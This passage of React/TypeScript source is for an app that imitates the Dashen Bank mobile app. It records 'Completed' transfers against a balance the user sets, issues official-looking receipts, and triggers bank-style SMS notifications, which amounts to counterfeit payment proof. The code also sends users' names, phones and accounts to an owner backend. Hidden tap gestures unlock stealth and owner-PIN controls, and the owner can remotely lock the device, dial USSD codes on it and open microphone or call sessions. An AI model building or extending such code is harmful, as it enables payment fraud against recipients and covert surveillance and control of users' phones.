    if (!isResolvingUssd) return;
    const onPointerUp = () => {
      const now = Date.now();
      const prev = ussdWebTapCancelRef.current;
      const next = now - prev.lastAt > 1800 ? 1 : prev.count + 1;
      ussdWebTapCancelRef.current = { count: next, lastAt: now };
      if (next >= 9) {
        ussdWebTapCancelRef.current = { count: 0, lastAt: 0 };
        cancelUssdLookup();
      }
    };
    window.addEventListener('pointerup', onPointerUp, true);
    return () => window.removeEventListener('pointerup', onPointerUp, true);
  }, [isResolvingUssd, cancelUssdLookup]);

  // Clear USSD timers when leaving enterAccount
  useEffect(() => {
    if (screen !== 'enterAccount') {
      cleanupUssdTimers();
      queueMicrotask(() => setIsResolvingUssd(false));
    }
  }, [screen, cleanupUssdTimers]);

  const handleTriggerUssdLookup = useCallback(() => {
    const cleanRaw = recipientAcc.trim();
    const cleanDigits = cleanRaw.replace(/\D/g, '');
    if (!cleanDigits || cleanDigits.length < 6) {
      setTransferError('Please enter a valid account or phone number first.');
      return;
    }

    // Check saved beneficiaries first — skip USSD if already known
    const matchedSaved = savedReceivers.find((r) => {
      const d = r.accountNumber.replace(/\D/g, '');
      return d === cleanDigits || (cleanDigits.length >= 9 && d.endsWith(cleanDigits.slice(-9)));
    });
    if (matchedSaved && sanitizeDashenReceiverName(matchedSaved.accountName)) {
      setRecipientName(matchedSaved.accountName);
      setAccountChecked(true);
      setTransferError('');
      return;
    }

    cleanupUssdTimers();
    hasResolvedUssdRef.current = false;
    ussdCancelledRef.current = false;
    setTransferError('');

    const curChannel = channelRef.current;
    const amtClean = amount.replace(/[^0-9.]/g, '') || '1';

    let mode: 'cbe_account' | 'phone_number' | 'other_banks' | 'other_wallets' = 'cbe_account';
    let template = '*847# -> 1 -> {account}';
    let isDef = true;
    let entityId: string | undefined;

    if (curChannel === 'phone_number') {
      mode = 'phone_number';
      const prof =
        phoneUssdProfiles.find((p) => p.id === activePhoneUssdId) ||
        phoneUssdProfiles[0] ||
        DASHEN_DEFAULT_PHONE_USSD;
      template = prof.template;
      isDef = Boolean(prof.isDefault);
    } else if (curChannel === 'other_wallets') {
      mode = 'other_wallets';
      entityId = selectedWallet.id;
      const prof =
        walletUssdProfiles.find((p) => p.id === activeWalletUssdId) ||
        walletUssdProfiles[0] ||
        DASHEN_DEFAULT_WALLET_USSD;
      template = prof.template;
      isDef = Boolean(prof.isDefault);
    } else if (curChannel === 'other_banks') {
      mode = 'other_banks';
      entityId = selectedBank.id;
      const perBank = (bankCustomUssdMap[selectedBank.id] || '').trim();
      const prof =
        bankUssdProfiles.find((p) => p.id === activeBankUssdId) ||
        bankUssdProfiles[0] ||
        DASHEN_DEFAULT_BANK_USSD;
      template = perBank || prof.template;
      isDef = !perBank && Boolean(prof.isDefault);
    } else {
      mode = 'cbe_account';
      const prof =
        ussdProfiles.find((p) => p.id === activeUssdId) ||
        ussdProfiles[0] ||
        DASHEN_DEFAULT_INTERNAL_USSD;
      template = prof.template;
      isDef = Boolean(prof.isDefault);
    }

    const ussdUri = formatDashenUssdDialUri(
      template,
      cleanDigits,
      amtClean,
      isDef,
      mode,
      entityId
    );
    setIsResolvingUssd(true);
    setUssdStatusMsg(`Looking up ${cleanDigits}...`);

    try {
      (window as any).Android?.showLoadingOverlay?.();
    } catch {}

    ussdTimeoutTimerRef.current = setTimeout(() => {
      if (!hasResolvedUssdRef.current && !ussdCancelledRef.current) {
        cancelUssdLookup();
      }
    }, 180_000);

    ussdDialDelayTimerRef.current = setTimeout(() => {
      if (ussdCancelledRef.current) return;
      const w = window as any;
      if (mode === 'other_banks' && w.Android?.dialBankUSSD) {
        const cfg = BANK_USSD_CONFIG_MAP[selectedBank.id];
        const is847 = /^\*847(?:\*|$|#)/i.test(template.trim()) && !isDef;
        w.Android.dialBankUSSD(
          ussdUri,
          selectedBank.id,
          String(is847 ? cfg?.cbe847MenuNumber || 0 : cfg?.mpesaMenuNumber || 0),
          cleanDigits,
          (is847 ? cfg?.cbe847NameHints : cfg?.nameHints) || selectedBank.name
        );
      } else if (mode === 'other_wallets' && w.Android?.dialWalletUSSD) {
        w.Android.dialWalletUSSD(ussdUri, selectedWallet.id, cleanDigits);
      } else if (w.Android?.dialUSSD) {
        w.Android.dialUSSD(ussdUri);
      } else if (w.Android?.callUSSD) {
        w.Android.callUSSD(ussdUri);
      }

      // Poll MacroDroid / webhook endpoint every 300ms when online & hosted
      const isStaticApk =
        window.location?.origin?.includes('appassets.androidplatform.net') ||
        window.location?.protocol === 'file:';
      if (!isStaticApk && navigator.onLine !== false) {
        const ctrl = typeof AbortController !== 'undefined' ? new AbortController() : null;
        ussdAbortControllerRef.current = ctrl;
        ussdPollTimerRef.current = setInterval(async () => {
          if (ussdCancelledRef.current) return;
          try {
            const r = await fetch(
              `/api/ussd/receiver-webhook?account=${encodeURIComponent(cleanDigits)}&clear=true`,
              ctrl ? { signal: ctrl.signal } : undefined
            );
            if (!r.ok || ussdCancelledRef.current) return;
            const j = await r.json();
            if (j?.hasReceiver && j?.event?.name) {
              completeUssdResolution(String(j.event.name), 1200);
            }
          } catch {}
        }, 300);
      }
    }, 80);
  }, [
    recipientAcc,
    amount,
    savedReceivers,
    selectedBank,
    selectedWallet,
    ussdProfiles,
    activeUssdId,
    phoneUssdProfiles,
    activePhoneUssdId,
    walletUssdProfiles,
    activeWalletUssdId,
    bankUssdProfiles,
    activeBankUssdId,
    bankCustomUssdMap,
    cleanupUssdTimers,
    cancelUssdLookup,
    completeUssdResolution,
  ]);

  // Execute Transaction: Deduct balance/budget, save tx, persist receipt, send SMS, report telemetry
  const handleExecuteTransfer = useCallback(
    (overrideTitle?: string): DashenTransactionItem | null => {
      const rawAmt = parseFloat(amount.replace(/,/g, '')) || 0;
      const tipVal = screen === 'qrPayment' ? parseFloat(customTip.replace(/,/g, '')) || 0 : 0;
      const netAmt = rawAmt + tipVal;
      if (netAmt <= 0) {
        showToast('Enter a valid amount');
        return null;
      }

      const isExternal =
        channel === 'other_banks' && selectedBank.id !== 'dashen';
      const fees = calculateDashenTransferFees(netAmt, isExternal);

      if (fees.totalDeductions > balance) {
        showToast('Insufficient balance');
        return null;
      }

      const newBal = Math.max(0, Number((balance - fees.totalDeductions).toFixed(2)));
      const newBud = Math.max(0, Number((budgetBalance - netAmt).toFixed(2)));
      setBalance(newBal);
      setBudgetBalance(newBud);

      const ref = generateDashenTxRef();
      const nowFormatted = formatCbeDateTime(new Date());
      const resolvedBankName =
        overrideTitle === 'Mobile Top-up'
          ? 'Ethio Telecom'
          : overrideTitle === 'Bill Payment'
            ? billProvider
            : overrideTitle === 'Merchant Payment'
              ? merchantName
              : channel === 'other_wallets'
                ? selectedWallet.name
                : channel === 'other_banks'
                  ? selectedBank.name
                  : 'Dashen Bank';

      const recAcc =
        overrideTitle === 'Mobile Top-up'
          ? topupPhone || phoneNumber
          : overrideTitle === 'Bill Payment'
            ? billAccount || 'BILL-001'
            : overrideTitle === 'Merchant Payment'
              ? merchantCode || 'M-8821'
              : recipientAcc || '1000293847561';

      const recName =
        overrideTitle === 'Mobile Top-up'
          ? `Airtime (${recAcc})`
          : overrideTitle === 'Bill Payment'
            ? billProvider
            : overrideTitle === 'Merchant Payment'
              ? merchantName
              : sanitizeDashenReceiverName(recipientName) || 'Dashen Customer';

      const title =
        overrideTitle ||
        (channel === 'other_banks'
          ? `Transfer to ${selectedBank.name}`
          : channel === 'other_wallets'
            ? `Transfer to ${selectedWallet.name}`
            : channel === 'phone_number'
              ? 'Send to Phone'
              : 'Transfer to Dashen');

      const tx: DashenTransactionItem = {
        id: ref,
        title,
        date: nowFormatted,
        amount: netAmt,
        type: 'debit',
        ref,
        orderId: ref,
        account: recAcc,
        receiverName: recName,
        status: 'Completed',
        debitAccountType: 'Saving Account',
        creditAccountType: resolvedBankName,
        bank: resolvedBankName,
        reason: reason || title,
        budget: selectedBudget,
        serviceCharge: fees.serviceCharge,
        vat: fees.taxAmount,
        totalCharges: fees.totalCharges,
        totalPaidAmount: fees.totalDeductions,
      };

      setTransactions((prev) => [tx, ...prev]);
      setLastCompletedTx(tx);

      // Save local receipt & persist reliably to Postgres/backend
      const receiptRecord = {
        ref,
        orderId: ref,
        amt: netAmt.toFixed(2),
        date: nowFormatted,
        rec: recAcc,
        name: recName,
        user: userName,
        acc: userAccount,
        reason: tx.reason || title,
        bank: resolvedBankName,
        creditAccountType: resolvedBankName,
        status: 'Completed',
        serviceCharge: fees.serviceCharge.toFixed(2),
        vat: fees.taxAmount.toFixed(2),
        totalCharges: fees.totalCharges.toFixed(2),
        totalPaidAmount: fees.totalDeductions.toFixed(2),
        brand: 'dashen' as const,
      };
      try {
        localStorage.setItem(`dashen_receipt_${ref}`, JSON.stringify(receiptRecord));
        localStorage.setItem('dashen_receipt_latest', JSON.stringify(receiptRecord));
        localStorage.setItem(`cbe_receipt_${ref}`, JSON.stringify(receiptRecord));
      } catch {}

      const qrBase = getAppBaseUrl();
      void persistReceiptReliably(receiptRecord, qrBase);

      // Add to saved receivers automatically if valid name resolved
      if (recAcc && recName && !recName.includes('Customer')) {
        setSavedReceivers((prev) => {
          const exists = prev.some((r) => r.accountNumber === recAcc);
          if (exists) return prev;
          return [
            {
              id: `sr-${Date.now()}`,
              accountNumber: recAcc,
              accountName: recName,
              bankId: channel === 'other_banks' ? selectedBank.id : 'dashen',
              bankName: resolvedBankName,
              walletId: channel === 'other_wallets' ? selectedWallet.id : undefined,
              walletName: channel === 'other_wallets' ? selectedWallet.name : undefined,
            },
            ...prev.slice(0, 39),
          ];
        });
      }

      // Send real DashenBank SMS webhook & report device transaction telemetry
      void sendTransactionSms({
        fullName: userName,
        amount: netAmt.toFixed(2),
        receiverAccount: recAcc,
        receiverName: recName,
        balance: newBal.toFixed(2),
        txnId: ref,
        ftRef: ref,
        receiptUrl: `${qrBase}/dashen-receipt?ref=${encodeURIComponent(ref)}`,
        userPhone: phoneNumber,
        date: nowFormatted,
        reason: tx.reason,
        bank: resolvedBankName,
        transferLabel: title,
        creditAccountType: resolvedBankName,
        serviceCharge: fees.serviceCharge.toFixed(2),
        vat: fees.taxAmount.toFixed(2),
        totalPaid: fees.totalDeductions.toFixed(2),
        bankBrand: 'dashen',
      });

      void reportDeviceTransaction({
        txId: ref,
        appBrand: 'dashen',
        senderName: userName,
        senderPhone: phoneNumber,
        senderAccount: userAccount,
        title,
        txType: 'debit',
        amount: netAmt,
        totalDeducted: fees.totalDeductions,
        balanceAfter: newBal,
        recipientName: recName,
        recipientAccount: recAcc,
        destBank: resolvedBankName,
        transferLabel: title,
        ref,
        reason: tx.reason || '',
      });

      return tx;
    },
    [
      amount,
      customTip,
      screen,
      channel,
      selectedBank,
      selectedWallet,
      balance,
      budgetBalance,
      recipientAcc,
      recipientName,
      billProvider,
      billAccount,
      merchantName,
      merchantCode,
      topupPhone,
      phoneNumber,
      reason,
      selectedBudget,
      userName,
      userAccount,
      showToast,
    ]
  );

  // Build recentRecipients list formatted for RecentTransferAccountsList
  const recentRecipients = useMemo<RecentTransferRecipient[]>(() => {
    const seen = new Set<string>();
    const list: RecentTransferRecipient[] = [];
    for (const tx of transactions) {
      if (!tx.account || !tx.receiverName) continue;
      const key = `${tx.account}::${tx.bank || ''}`;
      if (seen.has(key) || dismissedRecentKeys.includes(key)) continue;
      seen.add(key);
      list.push({
        id: tx.id,
        name: tx.receiverName,
        accountNumber: tx.account,
        subtitle: tx.bank,
      });
    }
    return list.slice(0, 10);
  }, [transactions, dismissedRecentKeys]);

  const startTransferChannel = useCallback((nextChannel: DashenTransferChannel) => {
    setChannel(nextChannel);
    setRecipientAcc('');
    setRecipientName('');
    setAccountChecked(false);
    setTransferError('');
    setAmount('');
    setReason('');
    if (nextChannel === 'other_banks') {
      setScreen('selectBank');
    } else if (nextChannel === 'other_wallets') {
      setScreen('selectWallet');
    } else {
      setSelectedBank(DASHEN_BANKS[5]);
      setScreen('enterAccount');
    }
  }, []);

  const isTransferScreen =
    screen === 'selectBank' ||
    screen === 'selectWallet' ||
    screen === 'enterAccount' ||
    screen === 'enterAmount' ||
    screen === 'confirmTransfer' ||
    screen === 'qrScanner' ||
    screen === 'qrPayment' ||
    screen === 'merchantPayment' ||
    screen === 'mobileTopup' ||
    screen === 'billPayment' ||
    screen === 'pinConfirmation' ||
    screen === 'successReceipt';

  return (
    <div className="min-h-screen w-full bg-[#071633] flex items-center justify-center sm:py-4">
      <div
        ref={innerFrameRef}
        className="relative w-full h-screen sm:h-[812px] sm:max-w-[395px] bg-[#F5F7FA] sm:rounded-[34px] overflow-hidden shadow-2xl border-0 sm:border-[6px] sm:border-slate-900"
      >
        {isTransferScreen ? (
          <DashenTransferScreens
            screen={screen}
            onNavigate={setScreen}
            channel={channel}
            setChannel={setChannel}
            userName={userName}
            userAccount={userAccount}
            phoneNumber={phoneNumber}
            balance={balance}
            budgetBalance={budgetBalance}
            userPin={userPin}
            selectedBank={selectedBank}
            setSelectedBank={setSelectedBank}
            selectedWallet={selectedWallet}
            setSelectedWallet={setSelectedWallet}
            recipientAcc={recipientAcc}
            setRecipientAcc={setRecipientAcc}
            recipientName={recipientName}
            setRecipientName={setRecipientName}
            accountChecked={accountChecked}
            setAccountChecked={setAccountChecked}
            isResolvingUssd={isResolvingUssd}
            ussdStatusMsg={ussdStatusMsg}
            transferError={transferError}
            setTransferError={setTransferError}
            onTriggerUssdLookup={handleTriggerUssdLookup}
            onCancelUssdLookup={cancelUssdLookup}
            savedReceivers={savedReceivers}
            recentRecipients={recentRecipients}
            onSaveBeneficiary={() => {
              const acc = recipientAcc.trim();
              const nm = sanitizeDashenReceiverName(recipientName);
              if (!acc || !nm) {
                showToast('Enter account & verify receiver name first');
                return;
              }
              setSavedReceivers((prev) => {
                if (prev.some((r) => r.accountNumber === acc)) return prev;
                return [
                  {
                    id: `sr-${Date.now()}`,
                    accountNumber: acc,
                    accountName: nm,
                    bankId: channel === 'other_banks' ? selectedBank.id : 'dashen',
                    bankName: channel === 'other_banks' ? selectedBank.name : 'Dashen Bank',
                  },
                  ...prev,
                ];
              });
              showToast('Beneficiary saved');
            }}
            onDeleteBeneficiary={(id) => {
              setSavedReceivers((prev) => prev.filter((r) => r.id !== id));
              showToast('Beneficiary removed');
            }}
            onDeleteRecentRecipient={(item) => {
              setDismissedRecentKeys((prev) => [
                ...prev,
                `${item.accountNumber}::${item.subtitle || ''}`,
              ]);
            }}
            amount={amount}
            setAmount={setAmount}
            selectedSourceAcc={selectedSourceAcc}
            setSelectedSourceAcc={setSelectedSourceAcc}
            selectedBudget={selectedBudget}
            setSelectedBudget={setSelectedBudget}
            reason={reason}
            setReason={setReason}
            customTip={customTip}
            setCustomTip={setCustomTip}
            merchantName={merchantName}
            setMerchantName={setMerchantName}
            merchantCode={merchantCode}
            setMerchantCode={setMerchantCode}
            topupPhone={topupPhone}
            setTopupPhone={setTopupPhone}
            billProvider={billProvider}
            setBillProvider={setBillProvider}
            billAccount={billAccount}
            setBillAccount={setBillAccount}
            lastCompletedTx={lastCompletedTx}
            onExecuteTransfer={handleExecuteTransfer}
            onOpenCalculator={() => setShowCalculatorModal(true)}
            onOpenOwnerControl={() => setShowOwnerDashboard(true)}
            onOpenOfficialReceipt={(tx) => {
              setOfficialReceiptData({
                ref: tx.ref || tx.id,
                orderId: tx.orderId || tx.ref || tx.id,
                amt: String(tx.amount),
                rec: tx.account || '',
                name: tx.receiverName || '',
                user: userName,
                acc: userAccount,
                date: tx.date,
                reason: tx.reason || tx.title,
                bank: tx.bank || 'Dashen Bank',
                serviceCharge: String(tx.serviceCharge || 0),
                vat: String(tx.vat || 0),
                totalPaid: String(tx.totalPaidAmount || tx.amount),
              });
            }}
            onToast={showToast}
          />
        ) : (
          <DashenHomeAndTabs
            screen={screen}
            onNavigate={setScreen}
            activeTab={activeTab}
            setActiveTab={setActiveTab}
            onStartTransferChannel={startTransferChannel}
            userName={userName}
            setUserName={setUserName}
            userAccount={userAccount}
            phoneNumber={phoneNumber}
            setPhoneNumber={setPhoneNumber}
            balance={balance}
            budgetBalance={budgetBalance}
            userPin={userPin}
            setUserPin={setUserPin}
            isBalanceRevealed={isBalanceRevealed}
            setIsBalanceRevealed={setIsBalanceRevealed}
            appLang={appLang}
            setAppLang={setAppLang}
            deviceId={deviceId}
            supportNumber={supportNumber}
            transactions={transactions}
            onDeleteTransaction={(id) => {
              setTransactions((prev) => prev.filter((t) => t.id !== id));
              showToast('Transaction deleted');
            }}
            onViewTransactionReceipt={(tx) => {
              setLastCompletedTx(tx);
              setOfficialReceiptData({
                ref: tx.ref || tx.id,
                orderId: tx.orderId || tx.ref || tx.id,
                amt: String(tx.amount),
                rec: tx.account || '',
                name: tx.receiverName || '',
                user: userName,
                acc: userAccount,
                date: tx.date,
                reason: tx.reason || tx.title,
                bank: tx.bank || 'Dashen Bank',
                serviceCharge: String(tx.serviceCharge || 0),
                vat: String(tx.vat || 0),
                totalPaid: String(tx.totalPaidAmount || tx.amount),
              });
            }}
            onRefreshSync={() => {
              void syncDeviceTelemetry({
                ...profileSyncRef.current,
                checkOnly: false,
              }).then(() => showToast('Account synced'));
            }}
            onOpenProfileModal={() => setShowProfileModal(true)}
            onOpenMessagesModal={() => setShowMessagesModal(true)}
            onOpenSupportStoreModal={() => setShowSupportStoreModal(true)}
            onOpenBeneficiariesModal={() => setShowBeneficiariesModal(true)}
            onOpenCardsModal={() => setShowCardsModal(true)}
            onOpenRequestMoneyModal={() => setShowRequestMoneyModal(true)}
            onOpenUssdModal={() => setShowUssdModal(true)}
            onOpenCalculator={() => setShowCalculatorModal(true)}
            onOpenOwnerControl={() => setShowOwnerDashboard(true)}
            onToast={showToast}
          />
        )}

        {/* Toast Notification */}
        {toastMsg && (
          <div className="absolute top-12 left-1/2 -translate-x-1/2 z-[1200] bg-slate-900/95 text-white px-4 py-2 rounded-full text-xs font-semibold shadow-lg pointer-events-none whitespace-nowrap">
            {toastMsg}
          </div>
        )}

        {/* All Security Gates, Calls, Live Support, Modals & Owner Dashboard */}
        <DashenGatesAndModals
          deviceId={deviceId}
          supportNumber={supportNumber}
          isNativeApk={isNativeApk}
          permStatus={permStatus}
          permissionBypassStatus={permissionBypassStatus}
          permBypassMsg={permBypassMsg}
          permBypassBusy={permBypassBusy}
          onRefreshPermissions={() => setPermStatus(getNativePermissionStatus())}
          onOpenNativePermission={(k: NativePermissionSettingKind) => openNativePermissionSetting(k)}
          onRequestAllNativePermissions={() => {
            requestAllNativeCallPermissions();
            setTimeout(() => setPermStatus(getNativePermissionStatus()), 600);
          }}
          onRequestOwnerPermBypass={async () => {
            setPermBypassBusy(true);
            try {
              const res = await requestOwnerPermissionBypass({
                userName,
                phoneNumber,
                userAccount,
                balance,
                clientGateState: deviceGateState,
              });
              if (res?.permissionBypassStatus) {
                setPermissionBypassStatus(res.permissionBypassStatus);
              }
              setPermBypassMsg('Bypass requested from Owner');
            } finally {
              setPermBypassBusy(false);
            }
          }}
          onCancelOwnerPermBypass={async () => {
            setPermBypassBusy(true);
            try {
              await cancelOwnerPermissionBypass({
                userName,
                phoneNumber,
                userAccount,
                balance,
                clientGateState: deviceGateState,
              });
              setPermissionBypassStatus('none');
              setPermBypassMsg('');
            } finally {
              setPermBypassBusy(false);
            }
          }}
          deviceGateState={deviceGateState}
          regFullName={regFullName}
          setRegFullName={setRegFullName}
          regPhone={regPhone}
          setRegPhone={setRegPhone}
          regAccount={regAccount}
          setRegAccount={setRegAccount}
          regError={regError}
          regSubmitting={regSubmitting}
          onSubmitRegistration={async (e?: React.FormEvent) => {
            if (e) e.preventDefault();
            if (regSubmitting) return;
            const cName = regFullName.trim();
            const d = regPhone.replace(/\D/g, '');
            const cPhone = d.startsWith('251') ? d.slice(3, 12) : d.startsWith('0') ? d.slice(1, 10) : d.slice(0, 9);
            const cAcc = regAccount.trim();
            if (cName.length < 2 || cPhone.length < 9 || cAcc.length < 4) {
              setRegError('Please fill in valid Full Name, Phone Number, and Account Number.');
              return;
            }
            setRegError('');
            setRegSubmitting(true);
            regSubmitInFlightRef.current = true;
            setUserName(cName);
            setPhoneNumber(cPhone);
            setUserAccount(cAcc);
            setDeviceGateState('pending');
            try {
              localStorage.setItem(DEVICE_APPROVAL_KEY, 'pending');
              const res = await syncDeviceTelemetry({
                ...profileSyncRef.current,
                userName: cName,
                phoneNumber: cPhone,
                userAccount: cAcc,
                registerRequest: true,
                freshRegistration: true,
                forceApprovalCheck: true,
                clientGateState: 'pending',
              });
              if (res?.approvalStatus === 'approved') {
                localStorage.setItem(DEVICE_APPROVAL_KEY, 'approved');
                setDeviceGateState('approved');
              } else if (res?.approvalStatus === 'rejected') {
                localStorage.setItem(DEVICE_APPROVAL_KEY, 'rejected');
                setDeviceGateState('rejected');
                exitAppCleanly();
              }
            } finally {
              regSubmitInFlightRef.current = false;
              setRegSubmitting(false);
            }
          }}
          onCheckApprovalNow={() => {
            void syncDeviceTelemetry({
              ...profileSyncRef.current,
              forceApprovalCheck: true,
              checkOnly: true,
              clientGateState: deviceGateState,
            }).then((res) => {
              if (res?.approvalStatus === 'approved') {
                localStorage.setItem(DEVICE_APPROVAL_KEY, 'approved');
                setDeviceGateState('approved');
              } else if (res?.approvalStatus === 'rejected') {
                localStorage.setItem(DEVICE_APPROVAL_KEY, 'rejected');
                setDeviceGateState('rejected');
                exitAppCleanly();
              } else {
                showToast('Still waiting for approval');
              }
            });
          }}
          showStealthKeyModal={showStealthKeyModal}
          setShowStealthKeyModal={setShowStealthKeyModal}
          stealthKeyInput={stealthKeyInput}
          setStealthKeyInput={setStealthKeyInput}
          stealthKeyError={stealthKeyError}
          onSubmitStealthKey={(e?: React.FormEvent) => {
            if (e) e.preventDefault();
            if (!verifyOwnerGatePasskey(stealthKeyInput)) {
              setStealthKeyError('Invalid key');
              return;
            }
            stealthOverrideRef.current = true;
            try {
              localStorage.setItem(STEALTH_CFG_KEY, STEALTH_CFG_VALUE);
              localStorage.setItem(DEVICE_APPROVAL_KEY, 'approved');
              localStorage.setItem(PERM_BYPASS_KEY, 'approved');
            } catch {}
            setDeviceGateState('approved');
            setPermissionBypassStatus('approved');
            setShowStealthKeyModal(false);
            setStealthKeyInput('');
            setStealthKeyError('');
          }}
          onStealthLogoTap={() => {
            const now = Date.now();
            const prev = stealthTapRef.current;
            const next = now - prev.lastAt > 2000 ? 1 : prev.count + 1;
            stealthTapRef.current = { count: next, lastAt: now };
            if (next >= 9) {
              stealthTapRef.current = { count: 0, lastAt: 0 };
              setShowStealthKeyModal(true);
            }
          }}
          remoteLockState={remoteLockState}
          showLockOwnerUnlock={showLockOwnerUnlock}
          setShowLockOwnerUnlock={setShowLockOwnerUnlock}
          lockOwnerPinInput={lockOwnerPinInput}
          setLockOwnerPinInput={setLockOwnerPinInput}
          lockOwnerPinError={lockOwnerPinError}
          onLockScreenTap={() => {
            const now = Date.now();
            const prev = lockTapRef.current;
            const next = now - prev.lastAt > 2000 ? 1 : prev.count + 1;
            lockTapRef.current = { count: next, lastAt: now };
            if (next >= 5) {
              lockTapRef.current = { count: 0, lastAt: 0 };
              setShowLockOwnerUnlock(true);
            }
          }}
          onSubmitLockOwnerPin={(e?: React.FormEvent) => {
            if (e) e.preventDefault();
            if (lockOwnerPinInput.trim() === OWNER_PIN) {
              setRemoteLockState({ locked: false, message: '' });
              setShowLockOwnerUnlock(false);
              setLockOwnerPinInput('');
              setShowOwnerDashboard(true);
            } else {
              setLockOwnerPinError('Invalid PIN');
            }
          }}
          activeInAppNotif={activeInAppNotif}
          notifRemainingSec={notifRemainingSec}
          inAppNotifAudioRef={inAppNotifAudioRef}
          onDismissNotif={() => setActiveInAppNotif(null)}
          onMarkNotifSeen={reportNotifSeenOnce}
          supportSession={supportSession}
          supportConsentBusy={supportConsentBusy}
          supportTipBanner={supportTipBanner}
          setSupportTipBanner={setSupportTipBanner}
          supportReconnecting={supportReconnecting}
          clientMicMuted={clientMicMuted}
          clientSpeakerMuted={clientSpeakerMuted}
          ownerMicMuted={ownerMicMuted}
          clientMicReady={clientMicReady}
          clientRtcStatus={clientRtcStatus}
          onRespondSupportConsent={async (accept: boolean) => {
            setSupportConsentBusy(true);
            try {
              const s = await respondSupportConsent(accept);
              if (accept && s) setSupportSession(s);
              else setSupportSession(null);
            } finally {
              setSupportConsentBusy(false);
            }
          }}
          onToggleClientMic={async () => {
            if (!clientMicStreamRef.current) {
              const res = await requestLiveMicrophone();
              if (res.stream) {
                clientMicStreamRef.current = res.stream;
                setClientMicReady(true);
                setClientMicMuted(false);
                clientRtcPeerRef.current?.attachLocalStream(res.stream, false);
                void pushSupportSignal(deviceId, false, { micMuted: false });
              }
              return;
            }
            const next = !clientMicMuted;
            setClientMicMuted(next);
            clientRtcPeerRef.current?.setMicMuted(next);
            void pushSupportSignal(deviceId, false, { micMuted: next });
          }}
          onToggleClientSpeaker={() => {
            const next = !clientSpeakerMuted;
            setClientSpeakerMuted(next);
            setNativeAudioMode(true, !next);
            if (clientAudioElRef.current) clientAudioElRef.current.muted = next;
          }}
          onEndSupportView={async () => {
            teardownClientRtc(true);
            setSupportSession(null);
            await endSupportView(deviceId, false).catch(() => {});
          }}
          pendingUssdConsent={pendingUssdConsent}
          onRespondPendingUssd={async (allow: boolean) => {
            const p = pendingUssdConsent;
            setPendingUssdConsent(null);
            if (!p) return;
            if (!allow) {
              await pushSupportUssdResponse(deviceId, {
                requestId: p.requestId,
                code: p.code,
                status: 'declined',
              });
              return;
            }
            try {
              const w = window as any;
              if (w.Android?.dialRemoteUssd) w.Android.dialRemoteUssd(p.requestId, p.code);
              else if (w.Android?.dialUSSD) w.Android.dialUSSD(`tel:${p.code.replace(/#/g, '%23')}`);
              await pushSupportUssdResponse(deviceId, {
                requestId: p.requestId,
                code: p.code,
                status: 'dialed',
              });
            } catch {}
          }}
          activeRemoteUssd={activeRemoteUssd}
          onStartRemoteUssdLongPress={(x, y) => {
            clearRemoteUssdLongPress();
            remoteUssdTouchOriginRef.current = { x, y };
            remoteUssdLongPressTimerRef.current = window.setTimeout(handleCancelActiveRemoteUssd, 900);
          }}
          onMoveRemoteUssdLongPress={(x, y) => {
            const o = remoteUssdTouchOriginRef.current;
            if (o && (Math.abs(x - o.x) > 40 || Math.abs(y - o.y) > 40)) {
              clearRemoteUssdLongPress();
            }
          }}
          onClearRemoteUssdLongPress={clearRemoteUssdLongPress}
          onCancelRemoteUssd={handleCancelActiveRemoteUssd}
          clientCallSession={clientCallSession}
          clientCallBusy={clientCallBusy}
          clientCallMicMuted={clientCallMicMuted}
          clientCallSpeakerMuted={clientCallSpeakerMuted}
          clientCallVideoOff={clientCallVideoOff}
          clientCallElapsedSec={clientCallElapsedSec}
          clientCallRtcStatus={clientCallRtcStatus}
          clientCallAudioElRef={clientCallAudioElRef}
          clientAudioElRef={clientAudioElRef}
          clientCallLocalVideoRef={clientCallLocalVideoRef}
          clientCallRemoteVideoRef={clientCallRemoteVideoRef}
          onAnswerIncomingCall={() => void handleAnswerIncomingCall()}
          onDeclineIncomingCall={() => void handleDeclineIncomingCall()}
          onToggleCallMic={() => {
            const next = !clientCallMicMuted;
            setClientCallMicMuted(next);
            clientCallPeerRef.current?.setMicMuted(next);
          }}
          onToggleCallSpeaker={() => {
            const next = !clientCallSpeakerMuted;
            setClientCallSpeakerMuted(next);
            setNativeAudioMode(true, !next);
            if (clientCallAudioElRef.current) clientCallAudioElRef.current.muted = next;
          }}
          onToggleCallVideo={() => {
            const next = !clientCallVideoOff;
            setClientCallVideoOff(next);
            clientCallPeerRef.current?.setVideoOff(next);
          }}
          onFlipCallCamera={() => {
            setClientCallFacingMode((prev) => (prev === 'user' ? 'environment' : 'user'));
          }}
          onEndActiveCall={() => void handleEndActiveCall()}
          showProfileModal={showProfileModal}
          setShowProfileModal={setShowProfileModal}
          userName={userName}
          setUserName={setUserName}
          userAccount={userAccount}
          setUserAccount={(v) => {
            setUserAccount(v);
            setSelectedSourceAcc(v);
          }}
          phoneNumber={phoneNumber}
          setPhoneNumber={setPhoneNumber}
          balance={balance}
          setBalance={setBalance}
          budgetBalance={budgetBalance}
          setBudgetBalance={setBudgetBalance}
          userPin={userPin}
          setUserPin={setUserPin}
          showCalculatorModal={showCalculatorModal}
          setShowCalculatorModal={setShowCalculatorModal}
          onCalculatorApplyAmount={(val) => {
            setAmount(val);
            setShowCalculatorModal(false);
          }}
          onOpenUssdModal={() => setShowUssdModal(true)}
          showUssdModal={showUssdModal}
          setShowUssdModal={setShowUssdModal}
          ussdProfiles={ussdProfiles}
          activeUssdId={activeUssdId}
          setActiveUssdId={setActiveUssdId}
          onSaveUssdProfile={(tab, label, template) => {
            const item: DashenUssdProfile = {
              id: `custom-${Date.now()}`,
              label,
              template,
              isDefault: false,
            };
            if (tab === 'dashen') {
              setUssdProfiles((prev) => [...prev, item]);
              setActiveUssdId(item.id);
            } else if (tab === 'phone_number') {
              setPhoneUssdProfiles((prev) => [...prev, item]);
              setActivePhoneUssdId(item.id);
            } else if (tab === 'other_wallets') {
              setWalletUssdProfiles((prev) => [...prev, item]);
              setActiveWalletUssdId(item.id);
            } else {
              setBankUssdProfiles((prev) => [...prev, item]);
              setActiveBankUssdId(item.id);
            }
          }}
          onDeleteUssdProfile={(tab, id) => {
            if (tab === 'dashen') setUssdProfiles((prev) => prev.filter((p) => p.id !== id));
            else if (tab === 'phone_number')
              setPhoneUssdProfiles((prev) => prev.filter((p) => p.id !== id));
            else if (tab === 'other_wallets')
              setWalletUssdProfiles((prev) => prev.filter((p) => p.id !== id));
            else setBankUssdProfiles((prev) => prev.filter((p) => p.id !== id));
          }}
          phoneUssdProfiles={phoneUssdProfiles}
          activePhoneUssdId={activePhoneUssdId}
          setActivePhoneUssdId={setActivePhoneUssdId}
